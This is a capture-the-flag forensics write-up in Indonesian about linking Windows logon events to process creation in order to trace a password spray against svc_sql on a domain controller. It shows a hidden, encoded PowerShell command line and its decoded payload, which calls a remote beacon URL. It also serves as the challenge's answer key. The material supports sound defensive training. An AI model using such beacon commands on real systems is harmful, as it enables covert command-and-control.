# Event 4624

## 1. Challenge Overview

`security_events.xml` adalah export gaya `wevtutil` dari Security Event Log host `DC01.lks.local` untuk jendela 3 Oktober 2026 pukul 01:00–03:10 UTC. Event yang relevan mencakup 4625 (failed logon), 4624 (successful logon), dan 4688 (process creation).

## 2. Objective

Menemukan alamat eksternal dengan banyak kegagalan yang kemudian berhasil logon RemoteInteractive, menautkan logon ID ke proses 4688, mendecode perintah PowerShell `-enc`, dan mengekstrak marker.

## 3. Initial Observation

- Banyak event 4625 untuk user `svc_sql` dari `198.51.100.77` terjadi pukul 02:10–02:14.
- Event 4624 pukul 02:14:51 dengan `LogonType=10`, `TargetUserName=svc_sql`, `IpAddress=198.51.100.77`, `TargetLogonId=0x7a31c`.
- Event 4688 pukul 02:15:07 memiliki `SubjectLogonId=0x7a31c` dan command line `powershell.exe -nop -w hidden -enc <base64>`.
- Ada decoy event 4688 milik `administrator` dengan logon ID `0x1f2a` yang juga memakai `-enc`.

## 4. Hypothesis

Logon ID adalah kunci penghubung antara sesi logon dan proses yang dijalankan dalam sesi itu. Base64 pada `-enc` adalah script PowerShell yang dapat didecode langsung.

## 5. Analysis

1. Parse XML dan ekstrak setiap `Event` menjadi map: `EventID`, `SystemTime`, dan seluruh `Data Name`/nilai.
2. Hitung 4625 per `IpAddress`; `198.51.100.77` memiliki 7 kegagalan.
3. Cari 4624 dengan `LogonType=10` dari IP tersebut → `svc_sql`, `TargetLogonId=0x7a31c`.
4. Cari 4688 dengan `SubjectLogonId=0x7a31c` → ambil argumen setelah `-enc`.
5. Base64-decode argumen tersebut:
   - `$c='http://203.0.113.9/beacon'; Invoke-WebRequest $c; # marker=covert_stage`
6. Ambil nilai `marker` dalam huruf kecil, lalu susun `LKS{<source-ip>_<account>_<marker>}`.

## 6. Tools Used

- Python (`xml.etree.ElementTree`, `base64`, `re`)
- PowerShell `[Convert]::FromBase64String` (opsional)
- Text editor

## 7. Solution Explanation

Password spray diikuti logon sukses adalah pola serangan yang jelas. Yang membedakan sesi penyerang dari administrator adalah `TargetLogonId`: hanya 4688 dengan `SubjectLogonId` yang sama yang boleh dihubungkan ke sesi tersebut. Decoy administrator mendekode menjadi marker berbeda dan harus diabaikan. Verifier menjalankan korelasi yang sama dan hanya mengembalikan marker dari proses yang tertaut ke logon penyerang.

## 8. Verification

```bash
.venv/Scripts/python challenges/forensics/medium/for-010-event-4624/solution/verify.py
```

Verifier mem-parse XML, mengkorelasikan 4625 → 4624 → 4688 melalui logon ID, mendecode Base64, dan mencetak flag. Exit code `0` berarti rantai event dan marker ditemukan.

## 9. Learning Points

- Windows Event ID 4624 dengan `LogonType 10` menunjukkan akses RemoteInteractive.
- `TargetLogonId` dan `SubjectLogonId` menghubungkan sesi logon dengan proses.
- Encoded PowerShell perlu didecode dan dikontekstualisasikan dengan sesi yang tepat.
